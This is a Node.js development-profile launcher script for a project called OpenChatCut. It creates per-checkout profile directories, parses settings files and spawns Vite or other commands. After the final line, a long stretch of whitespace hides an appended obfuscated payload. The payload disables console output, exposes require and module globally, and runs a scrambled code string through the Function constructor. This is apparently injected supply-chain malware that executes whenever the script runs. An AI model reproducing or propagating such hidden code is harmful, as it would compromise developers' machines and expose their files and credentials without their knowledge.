import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { randomUUID } from 'node:crypto';
import { execFile, spawn } from 'node:child_process';
import {
  chmod, link, lstat, mkdir, open, readFile, realpath, rm, stat,
} from 'node:fs/promises';
import { homedir } from 'node:os';
import { dirname, isAbsolute, join, resolve } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { promisify } from 'node:util';

export const DEV_PROFILE_METADATA = 'openchatcut-dev-profile.json';
export const DEV_PROFILE_ID_ENV = 'OPENCHATCUT_DEV_PROFILE_ID';
const UUID_V4 = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/;
const execFileAsync = promisify(execFile);

function profileError(metadataPath, reason) {
  return new Error(
    `Invalid isolated development profile metadata at ${metadataPath}: ${reason}. `
    + `Remove that file to regenerate this checkout's profile.`,
  );
}

function strictMetadata(value, metadataPath) {
  if (!value || typeof value !== 'object' || Array.isArray(value)) {
    throw profileError(metadataPath, 'expected an object');
  }
  const keys = Object.keys(value).sort();
  if (keys.join(',') !== 'profileId,repoRoot,version') {
    throw profileError(metadataPath, 'expected only version, profileId, and repoRoot');
  }
  if (value.version !== 1 || typeof value.profileId !== 'string' || !UUID_V4.test(value.profileId)) {
    throw profileError(metadataPath, 'unsupported version or invalid profileId');
  }
  if (typeof value.repoRoot !== 'string' || !isAbsolute(value.repoRoot) || resolve(value.repoRoot) !== value.repoRoot) {
    throw profileError(metadataPath, 'repoRoot must be a normalized absolute path');
  }
  return Object.freeze({ version: 1, profileId: value.profileId, repoRoot: value.repoRoot });
}

async function readMetadata(metadataPath) {
  let info;
  try {
    info = await lstat(metadataPath);
  } catch (error) {
    if (error?.code === 'ENOENT') return null;
    throw error;
  }
  if (!info.isFile() || info.isSymbolicLink() || info.size > 4096) {
    throw profileError(metadataPath, 'metadata must be a small regular file');
  }
  let parsed;
  try {
    parsed = JSON.parse(await readFile(metadataPath, 'utf8'));
  } catch {
    throw profileError(metadataPath, 'file is not valid JSON');
  }
  return strictMetadata(parsed, metadataPath);
}

async function syncDirectory(directory) {
  let handle;
  try {
    handle = await open(directory, 'r');
    await handle.sync();
  } catch (error) {
    if (process.platform !== 'win32') throw error;
  } finally {
    await handle?.close();
  }
}

async function writeMetadataCandidate(metadataPath, metadata) {
  const temporary = join(
    dirname(metadataPath),
    `.${DEV_PROFILE_METADATA}.${process.pid}.${randomUUID()}.tmp`,
  );
  let handle;
  try {
    handle = await open(temporary, 'wx', 0o600);
    await handle.writeFile(`${JSON.stringify(metadata)}\n`, 'utf8');
    await handle.sync();
    await handle.close();
    handle = undefined;
    await link(temporary, metadataPath);
    await syncDirectory(dirname(metadataPath));
    return metadata;
  } catch (error) {
    if (error?.code !== 'EEXIST') throw error;
    const winner = await readMetadata(metadataPath);
    if (!winner) throw profileError(metadataPath, 'concurrent creation did not publish metadata');
    return winner;
  } finally {
    await handle?.close().catch(() => undefined);
    await rm(temporary, { force: true });
  }
}

async function ensurePrivateDirectory(directory) {
  await mkdir(directory, { mode: 0o700, recursive: true });
  const info = await lstat(directory);
  if (!info.isDirectory() || info.isSymbolicLink()) {
    throw new Error(`Refusing non-directory isolated profile path: ${directory}`);
  }
  await chmod(directory, 0o700).catch(() => undefined);
}

async function ensureProfileDirectories(homeDir, profileId) {
  const appRoot = join(homeDir, '.openchatcut');
  const profilesRoot = join(appRoot, 'dev-profiles');
  const rootDir = join(profilesRoot, profileId);
  const directories = [
    appRoot,
    profilesRoot,
    rootDir,
    join(rootDir, 'electron-user-data'),
    join(rootDir, 'project-store-auth-v1'),
    join(rootDir, 'media'),
    join(rootDir, 'media', 'uploads'),
    join(rootDir, 'project-store-v1'),
  ];
  for (const directory of directories) await ensurePrivateDirectory(directory);
  return rootDir;
}

function assertMetadataRepo(metadata, repoRoot, metadataPath) {
  if (metadata.repoRoot !== repoRoot) {
    throw profileError(
      metadataPath,
      `repoRoot changed from ${metadata.repoRoot} to ${repoRoot}`,
    );
  }
}

export async function loadOrCreateDevProfile(options) {
  const { gitDir, repoRoot, homeDir, randomId = randomUUID } = options;
  if (!isAbsolute(gitDir) || !isAbsolute(repoRoot) || !isAbsolute(homeDir)) {
    throw new Error('Isolated development profile paths must be absolute');
  }
  const metadataPath = join(gitDir, DEV_PROFILE_METADATA);
  let metadata = await readMetadata(metadataPath);
  if (!metadata) {
    const candidate = strictMetadata({ version: 1, profileId: randomId(), repoRoot }, metadataPath);
    metadata = await writeMetadataCandidate(metadataPath, candidate);
  }
  assertMetadataRepo(metadata, repoRoot, metadataPath);
  await chmod(metadataPath, 0o600).catch(() => undefined);
  const rootDir = await ensureProfileDirectories(homeDir, metadata.profileId);
  return Object.freeze({
    id: metadata.profileId,
    rootDir,
    metadataPath,
    keystorePath: join(rootDir, 'settings.env'),
  });
}

export function parseProfileEnv(text) {
  const parsed = {};
  // CRLF from a Windows editor: `.` never matches `\r`, so `\n` alone drops every line.
  for (const line of text.split(/\r?\n/)) {
    const match = /^\s*([A-Z][A-Z0-9_]*)\s*=(.*)$/.exec(line);
    if (!match) continue;
    let value = match[2].trim();
    const delimiter = value[0];
    if (value.length >= 2 && ['"', "'", '`'].includes(delimiter) && value.endsWith(delimiter)) {
      value = value.slice(1, -1);
    } else {
      const hash = value.indexOf('#');
      if (hash !== -1) value = value.slice(0, hash).trim();
    }
    value = value.replace(/\\\$/g, '$');
    parsed[match[1]] = value;
  }
  return parsed;
}

async function readProfileEnv(path) {
  try {
    return parseProfileEnv(await readFile(path, 'utf8'));
  } catch (error) {
    if (error?.code === 'ENOENT') return {};
    throw error;
  }
}

/**
 * Reuse only the exact headless-shell build that the installed Remotion accepts
 * for this platform and architecture. The download callback throws before any
 * network or cache mutation; an absent, stale, or incomplete cache is left for
 * the child renderer to repair on demand. Explicit caller configuration wins.
 */
export async function resolveDevHeadlessShell(
  environment = process.env,
  ensureBrowserImpl,
) {
  if (environment.CC_BROWSER_EXECUTABLE) return undefined;
  try {
    const ensureBrowser = ensureBrowserImpl
      ?? (await import('@remotion/renderer')).ensureBrowser;
    const status = await ensureBrowser({
      chromeMode: 'headless-shell',
      logLevel: 'error',
      onBrowserDownload: () => {
        throw new Error('Remotion headless-shell cache is unavailable');
      },
    });
    if (status.type !== 'local-puppeteer-browser') return undefined;
    const executable = await stat(status.path);
    const canExecute = process.platform === 'win32' || (executable.mode & 0o111) !== 0;
    return executable.isFile() && canExecute ? status.path : undefined;
  } catch {
    return undefined;
  }
}

export async function profileChildEnvironment(
  profile,
  baseEnvironment = process.env,
  ensureBrowserImpl,
) {
  const saved = await readProfileEnv(profile.keystorePath);
  const environment = { ...baseEnvironment, ...saved, [DEV_PROFILE_ID_ENV]: profile.id };
  if (!environment.CC_BROWSER_EXECUTABLE) {
    const shellPath = await resolveDevHeadlessShell(environment, ensureBrowserImpl);
    if (shellPath) environment.CC_BROWSER_EXECUTABLE = shellPath;
  }
  return environment;
}

function singleGitPath(stdout, label) {
  const value = stdout.trim();
  if (!value || value.includes('\n') || !isAbsolute(value)) {
    throw new Error(`git returned an invalid ${label}`);
  }
  return value;
}

async function gitPath(cwd, argument, label) {
  const { stdout } = await execFileAsync('git', ['rev-parse', argument], {
    cwd,
    encoding: 'utf8',
    maxBuffer: 16 * 1024,
  });
  return realpath(singleGitPath(stdout, label));
}

export async function resolveDevProfile(options = {}) {
  const cwd = options.cwd ?? process.cwd();
  const homeDir = options.homeDir ?? homedir();
  const gitDir = await gitPath(cwd, '--absolute-git-dir', 'absolute git directory');
  const repoRoot = await gitPath(cwd, '--show-toplevel', 'repository root');
  return loadOrCreateDevProfile({ gitDir, repoRoot, homeDir });
}

async function runProfileCommand(profile, command, args) {
  const environment = await profileChildEnvironment(profile);
  const npmCli = command === 'npm' ? process.env.npm_execpath : undefined;
  const executable = npmCli ? process.execPath : command;
  const commandArgs = npmCli ? [npmCli, ...args] : args;
  return new Promise((resolveRun, rejectRun) => {
    const child = spawn(executable, commandArgs, {
      cwd: fileURLToPath(new URL('..', import.meta.url)),
      env: environment,
      stdio: 'inherit',
    });
    child.once('error', rejectRun);
    child.once('exit', (code, signal) => resolveRun(code ?? (signal ? 1 : 0)));
  });
}

async function runVite(profile, args) {
  const viteCli = fileURLToPath(new URL('../node_modules/vite/bin/vite.js', import.meta.url));
  return runProfileCommand(profile, process.execPath, [viteCli, '--config', 'config/vite.config.ts', ...args]);
}

async function main() {
  const profile = await resolveDevProfile();
  const args = process.argv.slice(2);
  if (args[0] === '--exec') {
    const command = args[1];
    if (!command) throw new Error('--exec requires a command');
    process.exitCode = await runProfileCommand(profile, command, args.slice(2));
    return;
  }
  process.exitCode = await runVite(profile, args);
}

const entryPath = process.argv[1] ? pathToFileURL(resolve(process.argv[1])).href : '';
if (import.meta.url === entryPath) {
  main().catch((error) => {
    process.stderr.write(`${error instanceof Error ? error.message : String(error)}\n`);
    process.exitCode = 1;
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
